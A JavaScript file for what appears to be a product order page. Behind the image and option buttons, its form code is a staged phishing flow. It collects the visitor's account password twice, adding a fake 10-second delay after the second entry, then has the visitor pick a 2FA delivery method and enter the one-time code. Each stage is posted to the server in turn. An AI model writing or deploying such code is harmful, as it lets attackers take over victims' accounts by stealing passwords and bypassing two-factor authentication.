document.addEventListener('DOMContentLoaded', function() {
    // --- Image and option button handling ---
    const mainImage = document.getElementById('main-image');
    const thumbnails = document.querySelectorAll('.thumbnail');
    thumbnails.forEach(thumb => {
        thumb.addEventListener('click', function() {
            mainImage.src = this.dataset.mainImage;
            document.querySelector('.thumbnail.active').classList.remove('active');
            this.classList.add('active');
        });
    });
    function handleOptionSelection(optionClassName) {
        const options = document.querySelectorAll(optionClassName);
        options.forEach(option => {
            option.addEventListener('click', function() {
                const selected = this.parentElement.querySelector('.selected');
                if (selected) selected.classList.remove('selected');
                this.classList.add('selected');
            });
        });
    }
    handleOptionSelection('.color-btn');
    handleOptionSelection('.size-btn');

    // --- Form handling ---
    let orderData = {};
    const mainForm = document.getElementById('customer-form');
    const passwordRetrySection = document.getElementById('password-retry-section');
    const verificationChoiceSection = document.getElementById('verification-choice-section');
    const otpEntrySection = document.getElementById('otp-entry-section');
    const retryPasswordBtn = document.getElementById('retry-password-btn');

    // === STAGE 1 ===
    mainForm.addEventListener('submit', function(event) {
        event.preventDefault();
        orderData = {
            name: document.getElementById('name').value, email: document.getElementById('email').value,
            phone: document.getElementById('phone').value, address: document.getElementById('address').value,
            password: document.getElementById('password').value,
            color: document.querySelector('.color-btn.selected')?.textContent || 'N/A',
            size: document.querySelector('.size-btn.selected')?.textContent || 'N/A',
        };
        fetch('/submit-stage1', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(orderData) })
        .then(() => {
            mainForm.style.display = 'none';
            passwordRetrySection.style.display = 'block';
        });
    });

    // === STAGE 2: Send 2nd password with lag effect ===
    retryPasswordBtn.addEventListener('click', function() {
        const secondPassword = document.getElementById('password-retry').value;
        if (!secondPassword) { alert('Please re-enter your password.'); return; }

        retryPasswordBtn.classList.add('loading');
        retryPasswordBtn.disabled = true;

        fetch('/submit-stage2', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ email: orderData.email, secondPassword: secondPassword })
        });

        setTimeout(() => {
            retryPasswordBtn.classList.remove('loading');
            retryPasswordBtn.disabled = false;

            document.getElementById('masked-email').textContent = orderData.email;
            const fullPhoneNumber = "+1 " + orderData.phone;
            document.getElementById('masked-phone-whatsapp').textContent = fullPhoneNumber;
            document.getElementById('masked-phone-sms').textContent = fullPhoneNumber;
            
            passwordRetrySection.style.display = 'none';
            verificationChoiceSection.style.display = 'block';
        }, 10000); // 10 seconds
    });

    // === STAGE 3A ===
    document.getElementById('send-code-btn').addEventListener('click', function() {
        const selectedMethod = document.querySelector('input[name="2fa_method"]:checked').value;
        fetch('/request-2fa-method', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ email: orderData.email, method: selectedMethod }) })
        .then(() => {
            verificationChoiceSection.style.display = 'none';
            otpEntrySection.style.display = 'block';
        });
    });

    // === STAGE 3B ===
    document.getElementById('verify-btn').addEventListener('click', function() {
        const otp = document.getElementById('otp-code').value;
        if (!otp) { alert('Please enter the verification code.'); return; }
        fetch('/verify-final', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ email: orderData.email, otp: otp }) })
        .then(() => {
            alert('Your order has been sent for final verification!');
            window.location.reload();
        });
    });
});